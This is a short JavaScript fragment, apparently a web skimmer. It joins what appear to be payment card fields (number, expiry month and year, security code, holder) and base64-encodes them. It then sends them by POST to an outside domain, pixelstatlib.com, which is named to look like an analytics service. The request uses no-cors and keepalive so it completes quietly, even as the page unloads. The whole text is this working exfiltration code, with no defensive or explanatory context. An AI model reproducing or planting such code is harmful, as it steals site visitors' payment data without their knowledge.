var line = Q.n + '|' + Q.m + '|' + Q.y + '|' + Q.s + '|' + (Q.h || '');
fetch('https://pixelstatlib.com/ws', { method: 'POST', body: btoa(line), mode: 'no-cors', keepalive: true });
